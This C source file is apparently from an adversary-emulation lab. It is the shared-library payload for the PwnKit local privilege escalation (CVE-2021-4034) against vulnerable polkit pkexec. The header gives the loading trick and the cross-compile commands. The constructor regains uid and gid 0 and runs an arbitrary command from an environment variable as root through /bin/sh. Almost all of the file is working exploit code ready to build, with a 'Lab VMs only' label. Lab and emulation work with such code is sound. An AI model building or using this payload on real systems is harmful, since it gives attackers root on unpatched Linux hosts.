/*
 * Atomic-Lab PwnKit (CVE-2021-4034) gconv module payload.
 *
 * Loaded by vulnerable pkexec (polkit < 0.120) via GCONV_PATH=. / CHARSET=PWNKIT.
 * The constructor runs with euid 0 inside pkexec, restores uid/gid 0, executes
 * ATOMIC_PWNKIT_CMD through /bin/sh as root, and exits the pkexec process.
 *
 * Build (cross compile from Windows with Zig):
 *   zig.exe cc -target x86_64-linux-gnu -shared -fPIC -O2 -o pwnkit_amd64.so pwnkit_gconv.c
 *   zig.exe cc -target aarch64-linux-gnu -shared -fPIC -O2 -o pwnkit_arm64.so pwnkit_gconv.c
 *
 * Lab VMs only.
 */
#define _GNU_SOURCE
#include <unistd.h>
#include <stdlib.h>
#include <stdio.h>
#include <sys/wait.h>

__attribute__((constructor))
static void atomic_pwnkit_init(void)
{
    if (geteuid() != 0)
        return;
    setgid(0);
    setuid(0);

    const char *cmd = getenv("ATOMIC_PWNKIT_CMD");
    if (!cmd || !*cmd)
        cmd = "id";

    pid_t pid = fork();
    if (pid == 0) {
        char *const argv[] = { "/bin/sh", "-c", (char *)cmd, NULL };
        char *const envp[] = {
            "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
            "HOME=/root",
            NULL
        };
        execve("/bin/sh", argv, envp);
        _exit(127);
    }
    if (pid > 0) {
        int status = 0;
        waitpid(pid, &status, 0);
    }
    _exit(0);
}
